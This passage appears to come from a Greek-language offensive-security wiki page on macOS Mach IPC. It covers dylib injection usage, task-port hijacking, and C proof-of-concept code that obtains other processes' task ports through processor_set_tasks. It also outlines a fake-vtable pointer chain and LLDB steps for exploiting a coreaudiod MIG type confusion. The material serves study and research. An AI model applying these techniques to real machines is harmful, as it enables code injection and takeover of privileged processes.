./inject <pid-of-mysleep> </path/to/lib.dylib>
```

### <span class="translation-source-anchor" id="thread-hijacking-via-task-port"></span>Υφαρπαγή νήματος μέσω Task port <a href="#step-1-thread-hijacking" id="step-1-thread-hijacking"></a>

Σε αυτή την τεχνική γίνεται υφαρπαγή ενός νήματος της διεργασίας:


{{#ref}}
macos-thread-injection-via-task-port.md
{{#endref}}

### <span class="translation-source-anchor" id="ανίχνευση-task-port-injection"></span><span class="translation-source-anchor" id="task-port-injection-detection"></span>Εντοπισμός έγχυσης μέσω Task Port

Η κλήση των `task_for_pid` ή `thread_create_*` αυξάνει έναν μετρητή στη δομή task του πυρήνα, στην οποία μπορεί να αποκτηθεί πρόσβαση από τη λειτουργία χρήστη με κλήση της task_info(task, TASK_EXTMOD_INFO, ...)

## <span class="translation-source-anchor" id="exception-ports"></span>Θύρες εξαιρέσεων

Όταν προκύπτει μια εξαίρεση σε ένα νήμα, αποστέλλεται στην καθορισμένη θύρα εξαιρέσεων του νήματος. Αν το νήμα δεν τη χειριστεί, αποστέλλεται στις θύρες εξαιρέσεων του task. Αν το task δεν τη χειριστεί, αποστέλλεται στη θύρα του host, την οποία διαχειρίζεται το launchd (όπου θα αναγνωριστεί η παραλαβή της). Αυτό ονομάζεται διαλογή εξαιρέσεων.

Σημειώστε ότι, συνήθως, αν η αναφορά δεν αντιμετωπιστεί σωστά, τελικά θα τη χειριστεί ο daemon ReportCrash. Ωστόσο, είναι δυνατόν να διαχειριστεί την εξαίρεση ένα άλλο νήμα στο ίδιο task· αυτό κάνουν τα εργαλεία αναφοράς σφαλμάτων όπως το `PLCreashReporter`.

## <span class="translation-source-anchor" id="άλλα-objects"></span><span class="translation-source-anchor" id="other-objects"></span>Άλλα αντικείμενα

### <span class="translation-source-anchor" id="clock"></span>Ρολόι

Κάθε χρήστης μπορεί να έχει πρόσβαση σε πληροφορίες για το ρολόι, αλλά για να ρυθμίσει την ώρα ή να τροποποιήσει άλλες ρυθμίσεις πρέπει να είναι root.

Για τη λήψη πληροφοριών, μπορούν να κληθούν συναρτήσεις από το υποσύστημα `clock`, όπως οι: `clock_get_time`, `clock_get_attributtes` ή `clock_alarm`\
Για την τροποποίηση τιμών, μπορεί να χρησιμοποιηθεί το υποσύστημα `clock_priv` με συναρτήσεις όπως οι `clock_set_time` και `clock_set_attributes`

### <span class="translation-source-anchor" id="processors-και-processor-set"></span><span class="translation-source-anchor" id="processors-and-processor-set"></span>Επεξεργαστές και σύνολο επεξεργαστών

Τα API επεξεργαστών επιτρέπουν τον έλεγχο ενός μεμονωμένου λογικού επεξεργαστή μέσω συναρτήσεων όπως οι `processor_start`, `processor_exit`, `processor_info` και `processor_get_assignment`.

Επιπλέον, τα API του **συνόλου επεξεργαστών** παρέχουν έναν τρόπο ομαδοποίησης πολλών επεξεργαστών. Είναι δυνατή η ανάκτηση του προεπιλεγμένου συνόλου επεξεργαστών με κλήση της **`processor_set_default`**.\
Ακολουθούν ορισμένα ενδιαφέροντα API για αλληλεπίδραση με το σύνολο επεξεργαστών:

- `processor_set_statistics`
- `processor_set_tasks`: Επιστρέφει έναν πίνακα δικαιωμάτων αποστολής για όλα τα task μέσα στο σύνολο επεξεργαστών
- `processor_set_threads`: Επιστρέφει έναν πίνακα δικαιωμάτων αποστολής για όλα τα νήματα μέσα στο σύνολο επεξεργαστών
- `processor_set_stack_usage`
- `processor_set_info`

Όπως αναφέρεται σε [**αυτή την ανάρτηση**](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/), στο παρελθόν αυτό επέτρεπε την παράκαμψη της προστασίας που αναφέρθηκε προηγουμένως, ώστε να αποκτηθούν θύρες task σε άλλες διεργασίες και να ελεγχθούν μέσω κλήσης της **`processor_set_tasks`**, αποκτώντας μια θύρα host σε κάθε διεργασία.<sup>[[10]](#references)</sup>\
Σήμερα χρειάζονται δικαιώματα root για τη χρήση αυτής της συνάρτησης και υπάρχει σχετική προστασία, οπότε θα μπορείτε να αποκτήσετε αυτές τις θύρες μόνο σε μη προστατευμένες διεργασίες.<sup>[[10]](#references)</sup>

Μπορείτε να το δοκιμάσετε με:

<details>

<summary><strong>κώδικας processor_set_tasks</strong></summary>

````c
// Main part of the code from https://newosxbook.com/articles/PST2.html
//gcc ./port_pid.c -o port_pid

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/sysctl.h>
#include <libproc.h>
#include <mach/mach.h>
#include <errno.h>
#include <string.h>
#include <mach/exception_types.h>
#include <mach/mach_host.h>
#include <mach/host_priv.h>
#include <mach/processor_set.h>
#include <mach/mach_init.h>
#include <mach/mach_port.h>
#include <mach/vm_map.h>
#include <mach/task.h>
#include <mach/task_info.h>
#include <mach/mach_traps.h>
#include <mach/mach_error.h>
#include <mach/thread_act.h>
#include <mach/thread_info.h>
#include <mach-o/loader.h>
#include <mach-o/nlist.h>
#include <sys/ptrace.h>

mach_port_t task_for_pid_workaround(int Pid)
{

  host_t        myhost = mach_host_self(); // host self is host priv if you're root anyway..
  mach_port_t   psDefault;
  mach_port_t   psDefault_control;

  task_array_t  tasks;
  mach_msg_type_number_t numTasks;
  int i;

   thread_array_t       threads;
   thread_info_data_t   tInfo;

  kern_return_t kr;

  kr = processor_set_default(myhost, &psDefault);

  kr = host_processor_set_priv(myhost, psDefault, &psDefault_control);
 if (kr != KERN_SUCCESS) { fprintf(stderr, "host_processor_set_priv failed with error %x\n", kr);
         mach_error("host_processor_set_priv",kr); exit(1);}

  printf("So far so good\n");

  kr = processor_set_tasks(psDefault_control, &tasks, &numTasks);
  if (kr != KERN_SUCCESS) { fprintf(stderr,"processor_set_tasks failed with error %x\n",kr); exit(1); }

  for (i = 0; i < numTasks; i++)
        {
                int pid;
                pid_for_task(tasks[i], &pid);
                printf("TASK %d PID :%d\n", i,pid);
				char pathbuf[PROC_PIDPATHINFO_MAXSIZE];
				if (proc_pidpath(pid, pathbuf, sizeof(pathbuf)) > 0) {
					printf("Command line: %s\n", pathbuf);
				} else {
					printf("proc_pidpath failed: %s\n", strerror(errno));
				}
            if (pid == Pid){
                printf("Found\n");
                return (tasks[i]);
            }
        }

   return (MACH_PORT_NULL);
} // end workaround



int main(int argc, char *argv[]) {
    /*if (argc != 2) {
        fprintf(stderr, "Usage: %s <PID>\n", argv[0]);
        return 1;
    }

    pid_t pid = atoi(argv[1]);
    if (pid <= 0) {
        fprintf(stderr, "Invalid PID. Please enter a numeric value greater than 0.\n");
        return 1;
    }*/

    int pid = 1;

    task_for_pid_workaround(pid);
    return 0;
}

```
````

</details>

## XPC

### <span class="translation-source-anchor" id="basic-information-1"></span>Βασικές πληροφορίες

Το XPC, που σημαίνει επικοινωνία μεταξύ διεργασιών XNU (του πυρήνα που χρησιμοποιεί το macOS), είναι ένα framework για την **επικοινωνία μεταξύ διεργασιών** στο macOS και το iOS. Το XPC παρέχει έναν μηχανισμό για **ασφαλείς, ασύγχρονες κλήσεις μεθόδων μεταξύ διαφορετικών διεργασιών** στο σύστημα. Αποτελεί μέρος του μοντέλου ασφάλειας της Apple, επιτρέποντας τη **δημιουργία εφαρμογών με διαχωρισμένα προνόμια**, όπου κάθε **στοιχείο** εκτελείται με **μόνο τα δικαιώματα που χρειάζεται** για να επιτελέσει τη λειτουργία του, περιορίζοντας έτσι την πιθανή ζημιά από μια παραβιασμένη διεργασία.

Για περισσότερες πληροφορίες σχετικά με το πώς **λειτουργεί αυτή η επικοινωνία** και πώς **θα μπορούσε να είναι ευάλωτη**, δείτε:


{{#ref}}
macos-xpc/
{{#endref}}

## <span class="translation-source-anchor" id="mig---mach-interface-generator"></span>MIG - Γεννήτρια Διεπαφών Mach

Το MIG δημιουργήθηκε για να **απλοποιήσει τη διαδικασία δημιουργίας κώδικα Mach IPC**. Αυτό συμβαίνει επειδή μεγάλο μέρος της εργασίας για τον προγραμματισμό RPC περιλαμβάνει τις ίδιες ενέργειες (συσκευασία ορισμάτων, αποστολή του μηνύματος, αποσυσκευασία των δεδομένων στον server...).

Το MIC ουσιαστικά **δημιουργεί τον απαραίτητο κώδικα** ώστε ο server και ο client να επικοινωνούν βάσει ενός δεδομένου ορισμού (σε IDL -γλώσσα ορισμού διεπαφών-). Ακόμη κι αν ο παραγόμενος κώδικας είναι άκομψος, ένας προγραμματιστής χρειάζεται μόνο να τον εισαγάγει και ο δικός του κώδικας θα είναι πολύ απλούστερος από πριν.

Για περισσότερες πληροφορίες, δείτε:


{{#ref}}
macos-mig-mach-interface-generator.md
{{#endref}}

## <span class="translation-source-anchor" id="mig-handler-type-confusion---fake-vtable-pointer-chain-hijack"></span>Σύγχυση τύπων σε MIG handler -> εκτροπή αλυσίδας δεικτών μέσω πλαστού vtable

Αν ένας MIG handler **ανακτά ένα αντικείμενο C++ βάσει ενός ID που παρέχεται μέσω μηνύματος Mach** (π.χ. από ένα εσωτερικό Object Map) και στη συνέχεια **υποθέτει έναν συγκεκριμένο τύπο χωρίς να επαληθεύει τον πραγματικό δυναμικό τύπο**, οι επόμενες εικονικές κλήσεις μπορούν να εκτελεστούν μέσω δεικτών που ελέγχει ο επιτιθέμενος. Στο `coreaudiod`του `com.apple.audio.audiohald` υπηρεσία (CVE-2024-54529), `_XIOContext_Fetch_Workgroup_Port` χρησιμοποίησε αυτό που εντοπίστηκε `HALS_Object` ως ένα `ioct` και εκτέλεσε μια κλήση vtable μέσω:<sup>[[9]](#references)</sup>

```asm
mov rax, qword ptr [rdi]
call qword ptr [rax + 0x168]  ; indirect call through vtable slot
```

Επειδή το `rax` προκύπτει από **πολλαπλές αποαναφορές**, η εκμετάλλευση απαιτεί μια δομημένη αλυσίδα δεικτών και όχι μία μόνο αντικατάσταση. Μια λειτουργική διάταξη:

1. Στο **αντικείμενο heap που ερμηνεύεται λανθασμένα** (αντιμετωπίζεται ως `ioct`), τοποθετήστε έναν **δείκτη στη θέση +0x68** προς μνήμη που ελέγχει ο επιτιθέμενος.
2. Σε αυτή την ελεγχόμενη μνήμη, τοποθετήστε έναν **δείκτη στη θέση +0x0** προς έναν **πλαστό vtable**.
3. Στον πλαστό vtable, γράψτε τον **στόχο της κλήσης στη θέση +0x168**, ώστε ο handler να μεταβεί σε κώδικα που έχει επιλέξει ο επιτιθέμενος όταν αποαναφέρει το `[rax+0x168]`.

Σε εννοιολογικό επίπεδο:

```
HALS_Object + 0x68  -> controlled_object
*(controlled_object + 0x0) -> fake_vtable
*(fake_vtable + 0x168)     -> RIP target
```

### <span class="translation-source-anchor" id="lldb-triage-to-anchor-the-gadget"></span>Διερεύνηση με LLDB για τον εντοπισμό του gadget

1. **Θέστε breakpoint στον handler όπου εμφανίζεται το σφάλμα** (ή στα `mach_msg`/`dispatch_mig_server`) και προκαλέστε το crash για να επιβεβαιώσετε την αλυσίδα dispatch (`HALB_MIGServer_server -> dispatch_mig_server -> _XIOContext_Fetch_Workgroup_Port`).
2. Στο frame του crash, κάντε disassemble για να εντοπίσετε τη **μετατόπιση της θέσης έμμεσης κλήσης** (`call qword ptr [rax + 0x168]`).
3. Εξετάστε τους καταχωρητές και τη μνήμη για να επαληθεύσετε από πού προέρχονται το `rdi` (βασικό αντικείμενο) και το `rax` (δείκτης vtable), καθώς και αν οι παραπάνω μετατοπίσεις είναι προσπελάσιμες με ελεγχόμενα δεδομένα.
4. Χρησιμοποιήστε τον χάρτη μετατοπίσεων για να διαμορφώσετε το heap σύμφωνα με την αλυσίδα **0x68 -> 0x0 -> 0x168** και να μετατρέψετε το type confusion σε αξιόπιστη κατάληψη της ροής ελέγχου μέσα στην υπηρεσία Mach.

## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Θύρες Mach – Τεκμηρίωση Darling](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)
- [2] [Έγχυση κώδικα στο macOS – knight.sc](https://knight.sc/malware/2019/03/15/code-injection-on-macos.html)
- [3] [knightsc/inject.c – έγχυση dylib μέσω dlopen σε απομακρυσμένο Mach task (Gist)](https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a)
- [4] [Μη μιλάτε όλοι ταυτόχρονα: Κλιμάκωση προνομίων στο macOS μέσω πλαστογράφησης audit token – Sector 7](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)
- [5] [XNU — `osfmk/mach/message.h` (δομές και flags μηνυμάτων Mach)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/message.h)
- [6] [XNU — `osfmk/mach/mach_port.defs` (διεπαφή MIG για τη διαχείριση θυρών)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/mach_port.defs)
- [7] [XNU — `osfmk/mach/task.defs` (`task_for_pid`, λειτουργίες θυρών thread/task)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/mach/task.defs)
- [8] [task_get_special_port – εγχειρίδιο MIT Darwin XNU](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html)
- [9] [Project Zero – Ηχητικό φράγμα 2](https://projectzero.google/2026/01/sound-barrier-2.html)
- [10] [Σχετικά με την ευπάθεια πρόσβασης στη μνήμη του πυρήνα μέσω της processor_set_tasks() – reverse.put.as](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/)
- [11] [XNU — `osfmk/ipc/ipc_port.h` (δικαιώματα θυρών και εσωτερική λειτουργία)](https://github.com/apple-oss-distributions/xnu/blob/main/osfmk/ipc/ipc_port.h)

{{#include ../../../../banners/hacktricks-training.md}}
